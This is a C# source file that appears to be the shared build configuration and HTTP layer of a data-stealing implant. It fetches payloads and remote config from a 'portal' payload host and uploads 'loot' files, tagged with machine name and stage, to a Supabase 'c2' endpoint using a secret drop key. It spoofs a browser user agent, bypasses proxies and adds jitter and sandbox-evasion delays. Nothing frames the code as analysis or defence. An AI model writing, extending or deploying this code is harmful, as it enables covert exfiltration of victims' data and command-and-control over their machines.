// Shared build config + HTTP layer.
// @@BASE@@ = portal (payload host), @@PAGE@@ = portal page key,
// @@UP@@/@@PUB@@/@@KEY@@ = Supabase loot ingest.
using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Text;
using System.Threading;

static class C {
    public const string Base = "@@BASE@@";   // https://<portal-host> - payload only
    public const string Page = "@@PAGE@@";   // ?k= on every portal request
    public const string Up   = "@@UP@@";     // .../functions/v1/c2 - loot only
    public const string Pub  = "@@PUB@@";    // publishable key
    public const string Key  = "@@KEY@@";    // X-Drop-Key (secret)

    public const string PathP   = "/p";
    public const string PathS   = "/s";
    public const string PathCfg = "/cfg";

    public const int JitterMs  = 30000;
    public const int SandboxMs = 90000;
    public const int MaxUp     = 48 * 1024 * 1024;

    public const string UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) " +
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

    static readonly Random R = new Random(Guid.NewGuid().GetHashCode());

    public static void Sleep(int baseMs, int jitterMs) {
        int ms = baseMs;
        if (jitterMs > 0) lock (R) ms += R.Next(0, jitterMs);
        if (ms > 0) Thread.Sleep(ms);
    }
}

static class H {
    static H() {
        try { ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072; } catch { }
        try { ServicePointManager.Expect100Continue = false; } catch { }
        try { ServicePointManager.DefaultConnectionLimit = 8; } catch { }
    }

    static string Slash(string p) {
        return p.Length > 0 && p[0] == '/' ? p : "/" + p;
    }

    // Payload: portal host, gated by the page key in the query string.
    static HttpWebRequest Pull(string path, int timeout) {
        string q = C.Page.Length > 0 ? "?k=" + Uri.EscapeDataString(C.Page) : "";
        HttpWebRequest r = (HttpWebRequest)WebRequest.Create(C.Base + Slash(path) + q);
        r.UserAgent = C.UA;
        r.Timeout = timeout;
        r.ReadWriteTimeout = timeout;
        r.KeepAlive = false;
        r.Proxy = null;
        r.AllowAutoRedirect = true;
        return r;
    }

    // Loot: Supabase. apikey clears the gateway, X-Drop-Key is the gate.
    static HttpWebRequest Loot(string path, int timeout) {
        HttpWebRequest r = (HttpWebRequest)WebRequest.Create(C.Up + Slash(path));
        r.UserAgent = C.UA;
        r.Timeout = timeout;
        r.ReadWriteTimeout = timeout;
        r.KeepAlive = false;
        r.Proxy = null;
        r.AllowAutoRedirect = true;
        if (C.Pub.Length > 0) {
            r.Headers.Add("apikey", C.Pub);
            r.Headers.Add("Authorization", "Bearer " + C.Pub);
        }
        if (C.Key.Length > 0) r.Headers.Add("X-Drop-Key", C.Key);
        return r;
    }

    public static byte[] Get(string path) {
        for (int i = 0; i < 3; i++) {
            try {
                HttpWebRequest r = Pull(path, 60000);
                using (HttpWebResponse resp = (HttpWebResponse)r.GetResponse())
                using (Stream s = resp.GetResponseStream())
                using (MemoryStream ms = new MemoryStream()) {
                    byte[] buf = new byte[81920];
                    int n;
                    while ((n = s.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
                    if (ms.Length == 0) return null;
                    return ms.ToArray();
                }
            } catch {
                C.Sleep(1200 * (i + 1), 800);
            }
        }
        return null;
    }

    static void Part(Stream s, string boundary, string name, string filename, byte[] val) {
        StringBuilder sb = new StringBuilder();
        sb.Append("--").Append(boundary).Append("\r\n");
        sb.Append("Content-Disposition: form-data; name=\"").Append(name).Append('"');
        if (filename != null) sb.Append("; filename=\"").Append(filename).Append('"');
        sb.Append("\r\nContent-Type: ");
        sb.Append(filename != null ? "application/octet-stream" : "text/plain; charset=utf-8");
        sb.Append("\r\n\r\n");
        byte[] h = Encoding.UTF8.GetBytes(sb.ToString());
        s.Write(h, 0, h.Length);
        if (val != null && val.Length > 0) s.Write(val, 0, val.Length);
        s.Write(new byte[] { 13, 10 }, 0, 2);
    }

    public static bool Post(string filename, byte[] data, string machine, string stage) {
        if (data == null) data = new byte[0];
        if (data.Length > C.MaxUp) return false;

        for (int attempt = 0; attempt < 3; attempt++) {
            try {
                string b = "----" + Guid.NewGuid().ToString("N");
                HttpWebRequest r = Loot("/up", 180000);
                r.Method = "POST";
                r.ContentType = "multipart/form-data; boundary=" + b;

                using (MemoryStream ms = new MemoryStream()) {
                    Part(ms, b, "machine", null, Encoding.UTF8.GetBytes(machine));
                    Part(ms, b, "stage", null, Encoding.UTF8.GetBytes(stage));
                    Part(ms, b, "file", filename, data);
                    byte[] tail = Encoding.ASCII.GetBytes("--" + b + "--\r\n");
                    ms.Write(tail, 0, tail.Length);

                    r.ContentLength = ms.Length;
                    using (Stream s = r.GetRequestStream()) ms.WriteTo(s);
                }

                using (HttpWebResponse resp = (HttpWebResponse)r.GetResponse())
                    if ((int)resp.StatusCode >= 200 && (int)resp.StatusCode < 300) return true;
            } catch { }
            C.Sleep(2500 * (attempt + 1), 1500);
        }
        return false;
    }

    public static Dictionary<string, string> Cfg() {
        Dictionary<string, string> d = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        byte[] raw = Get(C.PathCfg);
        if (raw == null) return d;
        foreach (string line in Encoding.UTF8.GetString(raw).Split('\n')) {
            string l = line.Trim();
            if (l.Length == 0 || l[0] == '#') continue;
            int i = l.IndexOf('=');
            if (i <= 0) continue;
            d[l.Substring(0, i).Trim()] = l.Substring(i + 1).Trim();
        }
        return d;
    }

    public static bool Flag(Dictionary<string, string> cfg, string k) {
        string v;
        return cfg.TryGetValue(k, out v) && (v == "1" || v.Equals("true", StringComparison.OrdinalIgnoreCase));
    }

    public static byte[] Gz(byte[] d) {
        using (MemoryStream o = new MemoryStream()) {
            using (GZipStream g = new GZipStream(o, CompressionMode.Compress, true)) g.Write(d, 0, d.Length);
            return o.ToArray();
        }
    }

    public static byte[] Sub(byte[] b, int off, int len) {
        byte[] r = new byte[len];
        Buffer.BlockCopy(b, off, r, 0, len);
        return r;
    }

    public static string Safe(string s) {
        if (string.IsNullOrEmpty(s)) return "unknown";
        StringBuilder sb = new StringBuilder();
        foreach (char ch in s) sb.Append(char.IsLetterOrDigit(ch) || ch == '.' || ch == '-' || ch == '_' ? ch : '_');
        string r = sb.ToString();
        return r.Length > 64 ? r.Substring(0, 64) : r;
    }
}
